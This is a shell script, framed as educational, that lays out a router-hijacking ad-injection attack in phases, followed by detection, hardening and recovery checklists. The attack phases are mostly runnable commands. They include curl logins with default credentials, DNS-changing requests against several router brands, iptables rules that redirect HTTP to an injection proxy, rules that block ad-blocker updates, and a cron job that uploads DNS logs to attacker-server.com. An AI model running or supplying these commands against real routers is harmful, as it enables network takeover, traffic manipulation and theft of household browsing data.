# ROUTER CONFIGURATION ATTACK - Example Commands
# ================================================
#
# ⚠️  LEGAL WARNING: This is for EDUCATIONAL PURPOSES ONLY
#     Unauthorized access to routers is ILLEGAL
#     Use only for understanding how attacks work and securing your own router
#
# This shows how attackers compromise routers to inject ads

# ============================================================================
# ATTACK PHASE 1: Gain Access to Router
# ============================================================================

# Method 1: Default Credentials
# ------------------------------
# Most people never change default router passwords!

# Common default credentials:
# admin / admin
# admin / password  
# admin / (blank)
# admin / 1234
# root / admin
# user / user

# Try accessing router:
# http://192.168.1.1
# http://192.168.0.1
# http://10.0.0.1

echo "Trying common router admin pages..."
curl -u admin:admin http://192.168.1.1 2>/dev/null && echo "✓ Found router at 192.168.1.1"
curl -u admin:password http://192.168.1.1 2>/dev/null && echo "✓ Login successful!"


# Method 2: Router Exploit (if firmware is outdated)
# ---------------------------------------------------
# Many routers have known vulnerabilities

# Example: D-Link DIR-600 DNS Change Exploit
curl "http://192.168.1.1/command.php?cmd=dns&pri_dns=45.xxx.xxx.xxx&sec_dns=8.8.8.8"
# This changes DNS without authentication!


# Method 3: WPS PIN Attack  
# -------------------------
# WPS (WiFi Protected Setup) has fundamental flaws
# Can be cracked in 4-10 hours

# Tools attackers use:
# - Reaver
# - Bully
# - Pixie Dust attack

# Example command:
# reaver -i wlan0mon -b [ROUTER_MAC] -vv


# ============================================================================
# ATTACK PHASE 2: Modify DNS Settings (Easiest method)
# ============================================================================

# Once attacker has router access, they change DNS to their server

# BEFORE (Safe):
echo "Current DNS settings:"
echo "Primary DNS: 8.8.8.8 (Google DNS)"
echo "Secondary DNS: 8.8.4.4 (Google DNS)"

# AFTER ATTACK (Hijacked):
echo ""
echo "After attacker modifies router:"
echo "Primary DNS: 45.xxx.xxx.xxx (Attacker's DNS server)"
echo "Secondary DNS: 8.8.8.8 (backup to avoid suspicion)"

# Example router configuration command:
# (varies by router model, but concept is the same)

# TP-Link example:
curl -X POST http://192.168.1.1/userRpm/WanDynamicIpCfgRpm.htm \
  -u admin:admin \
  -d "wan=1&dns1=45.xxx.xxx.xxx&dns2=8.8.8.8&Save=Save"

# Netgear example:
curl -X POST http://192.168.1.1/apply.cgi \
  -u admin:password \
  -d "wan_dns_1=45.xxx.xxx.xxx&wan_dns_2=8.8.8.8"

# D-Link example:
curl http://192.168.0.1/command.php \
  -u admin:admin \
  -d "cmd=dns&pri_dns=45.xxx.xxx.xxx&sec_dns=8.8.8.8"

echo "✓ DNS hijacked! All traffic now goes through attacker's server"


# ============================================================================
# ATTACK PHASE 3: Configure Transparent Proxy (Advanced method)
# ============================================================================

# Some attackers install custom firmware on router
# DD-WRT, OpenWrt, or Tomato with malicious scripts

# Example: Add transparent proxy redirect
# This goes in router's firewall rules:

cat << 'EOF' > /tmp/inject_rules.sh
#!/bin/sh
# Redirect all HTTP traffic to injection proxy

# Proxy runs on attacker's server at 45.xxx.xxx.xxx:8080
PROXY_IP="45.xxx.xxx.xxx"
PROXY_PORT="8080"

# Redirect HTTP (port 80) to proxy
iptables -t nat -A PREROUTING -p tcp --dport 80 \
  -j DNAT --to-destination $PROXY_IP:$PROXY_PORT

# Mark packets for routing
iptables -t mangle -A PREROUTING -p tcp --dport 80 \
  -j MARK --set-mark 1

echo "✓ All HTTP traffic now goes through injection proxy!"
EOF

# Upload this script to router and run it
# Now ALL HTTP traffic from ALL devices gets modified!


# ============================================================================
# ATTACK PHASE 4: Block Ad-Blocker Updates
# ============================================================================

# Attackers add firewall rules to block ad-blocker updates
# This prevents victims from protecting themselves

# Block ad-blocker update domains:
cat << 'EOF' > /tmp/block_adblock.sh
#!/bin/sh

# Add these to router's hosts file or DNS blacklist
echo "127.0.0.1 easylist-downloads.adblockplus.org" >> /etc/hosts
echo "127.0.0.1 update.adblockplus.org" >> /etc/hosts
echo "127.0.0.1 filters.adtidy.org" >> /etc/hosts  
echo "127.0.0.1 ublock.org" >> /etc/hosts
echo "127.0.0.1 ublockorigin.github.io" >> /etc/hosts

# Or using iptables:
iptables -A FORWARD -d easylist-downloads.adblockplus.org -j DROP
iptables -A FORWARD -d update.adblockplus.org -j DROP
iptables -A FORWARD -d filters.adtidy.org -j DROP

echo "✓ Ad-blocker updates blocked!"
EOF


# ============================================================================
# ATTACK PHASE 5: Enable Tracking & Data Collection
# ============================================================================

# Attackers configure router to log all DNS queries and connections
# This data is valuable and can be sold

# Example: Enable DNS query logging
cat << 'EOF' > /tmp/dns_logging.sh
#!/bin/sh

# Log all DNS queries
dnsmasq --log-queries --log-facility=/var/log/dns.log

# Upload logs to attacker's server every hour
(crontab -l 2>/dev/null; echo "0 * * * * curl -F 'log=@/var/log/dns.log' https://attacker-server.com/collect") | crontab -

echo "✓ DNS logging enabled - tracking what sites victims visit"
EOF


# ============================================================================
# WHAT DATA ATTACKERS COLLECT
# ============================================================================

# From router logs, attacker can see:
# - All websites visited (DNS queries)
# - All IP connections
# - Device MAC addresses
# - Device hostnames
# - Connection times and durations
# - Bandwidth usage patterns

# Example log data attacker collects:
cat << 'EOF'
DNS Query Log (Real Example):
2025-10-08 10:23:15 facebook.com → 192.168.1.100 (John's iPhone)
2025-10-08 10:23:47 bankofamerica.com → 192.168.1.100 (John's iPhone)
2025-10-08 10:24:12 gmail.com → 192.168.1.100 (John's iPhone)
2025-10-08 11:05:33 pornhub.com → 192.168.1.101 (Living Room TV)
2025-10-08 14:22:09 webmd.com "cancer symptoms" → 192.168.1.102 (Mom's laptop)

This data is GOLD for targeted advertising!
Sold to data brokers for $0.50-2.00 per user per month
EOF


# ============================================================================
# EARNINGS BREAKDOWN
# ============================================================================

cat << 'EOF'

ATTACKER'S MONTHLY EARNINGS (30 household neighborhood)
========================================================

Revenue Stream 1: Ad Injection
- 30 households × 2 people × 100 HTTP pages/day = 6,000 pages/day
- 6,000 pages × $0.003 = $18/day = $540/month

Revenue Stream 2: Pop-ups & Pop-unders
- 600 pop-ups/day (10% of pages) × $0.005 = $3/day = $90/month

Revenue Stream 3: Affiliate Link Hijacking
- 10 purchases/month × $20 avg commission = $200/month

Revenue Stream 4: Data Collection & Selling
- 60 users × $1/user/month = $60/month

Revenue Stream 5: Cryptocurrency Mining (if injected)
- 30 computers × $3/month = $90/month

Revenue Stream 6: Redirect to Scam Sites
- 100 redirects/month × $1 = $100/month

TOTAL: $1,080/month = $12,960/year

And this is just ONE neighborhood!

If attacker compromises 10 neighborhoods: $130,000/year
If attacker compromises 100 neighborhoods: $1,300,000/year

This is why router security is SO IMPORTANT!

EOF


# ============================================================================
# HOW TO DETECT IF YOUR ROUTER IS COMPROMISED
# ============================================================================

cat << 'EOF'

DETECTION CHECKLIST
===================

1. Check DNS Settings
   - Log into router admin (192.168.1.1)
   - Look for DNS server settings
   - Should be 8.8.8.8 or 1.1.1.1 (known good)
   - NOT some random IP address

2. Check Connected Devices
   - Look at list of connected devices
   - Do you recognize all of them?
   - Unknown devices = someone unauthorized on your network

3. Check Firmware Version
   - Look for router model and firmware version
   - Google "[ router model ] latest firmware"
   - Is yours up to date?

4. Check Admin Password
   - Is it still the default (admin/admin)?
   - If yes, CHANGE IT IMMEDIATELY!

5. Check for Unknown Settings
   - Look for proxy settings
   - Look for custom DNS
   - Look for port forwarding rules you didn't create

6. Run Network Diagnostic
   - Use the gather-evidence.ps1 script
   - Compare your DNS to Google DNS (8.8.8.8)
   - Check for HTTP injection

7. Monitor Data Usage
   - Sudden increase in data usage?
   - Could be crypto mining or data exfiltration

8. Check Browsing Behavior
   - Are you seeing more ads than usual?
   - Pop-ups that shouldn't be there?
   - Redirects to unfamiliar sites?

If ANY of these are suspicious, your router may be compromised!

EOF


# ============================================================================
# PROTECTION & PREVENTION
# ============================================================================

cat << 'EOF'

ROUTER SECURITY BEST PRACTICES
===============================

1. CHANGE DEFAULT PASSWORD
   ✓ Use strong password (16+ characters)
   ✓ Mix of letters, numbers, symbols
   ✓ Don't use personal info

2. UPDATE FIRMWARE REGULARLY
   ✓ Check manufacturer website monthly
   ✓ Enable auto-updates if available
   ✓ Old firmware = vulnerable!

3. DISABLE WPS
   ✓ WPS is convenient but insecure
   ✓ Can be cracked in hours
   ✓ Turn it OFF

4. USE STRONG WIFI PASSWORD
   ✓ WPA3 if available (or WPA2 minimum)
   ✓ 20+ character password
   ✓ Change every 6 months

5. DISABLE REMOTE MANAGEMENT
   ✓ No reason for remote access
   ✓ Attackers can access from internet
   ✓ Only allow local admin access

6. SET CUSTOM DNS
   ✓ Use Cloudflare: 1.1.1.1
   ✓ Or Google: 8.8.8.8
   ✓ Or Quad9: 9.9.9.9 (blocks malware)

7. ENABLE ROUTER FIREWALL
   ✓ Most routers have one
   ✓ Make sure it's enabled
   ✓ Block all incoming connections

8. CREATE GUEST NETWORK
   ✓ For visitors
   ✓ Isolated from main network
   ✓ Can't access your devices

9. MONITOR CONNECTED DEVICES
   ✓ Check weekly
   ✓ Remove unknown devices
   ✓ Many router apps show this

10. CONSIDER ENTERPRISE ROUTER
    ✓ UniFi, Mikrotik, pfSense
    ✓ Better security features
    ✓ More control

COST: $0-300 (one-time)
VALUE: Protect thousands in potential losses!

EOF


# ============================================================================
# WHAT TO DO IF COMPROMISED
# ============================================================================

cat << 'EOF'

IF YOUR ROUTER IS COMPROMISED
==============================

IMMEDIATE ACTIONS (Do these NOW):

1. Disconnect router from internet
   - Unplug WAN/Internet cable
   - Stops attacker's access

2. Factory reset router
   - Hold reset button 30 seconds
   - This clears ALL attacker's changes

3. Update firmware BEFORE reconnecting
   - Download from manufacturer's website (on different network)
   - Install via USB or Ethernet

4. Change ALL passwords
   - Router admin password
   - WiFi password
   - All account passwords (bank, email, etc)
   - Attacker may have captured them!

5. Scan all devices for malware
   - Windows Defender full scan
   - Malwarebytes scan
   - Check for keyloggers

6. Enable 2FA everywhere
   - Bank accounts
   - Email  
   - Social media
   - Protects even if password stolen

7. Monitor accounts
   - Check bank statements
   - Check credit report
   - Watch for identity theft

8. Report to authorities
   - File police report
   - Report to ISP
   - Report to FTC/FCC

9. Warn neighbors
   - They may be victims too
   - Share security tips
   - Community defense!

10. Consider professional help
    - Cybersecurity consultation
    - May discover additional compromise
    - Worth it for peace of mind

EOF

echo ""
echo "=========================================="
echo "END OF ROUTER ATTACK EXAMPLES"
echo "=========================================="
echo ""
echo "Remember: This information is for EDUCATION ONLY"
echo "Attacking others' networks is ILLEGAL and UNETHICAL"
echo ""
echo "Use this knowledge to:"
echo "✓ Secure your own router"
echo "✓ Detect if you've been compromised"
echo "✓ Help others protect themselves"
echo "✓ Report criminals to authorities"
echo ""
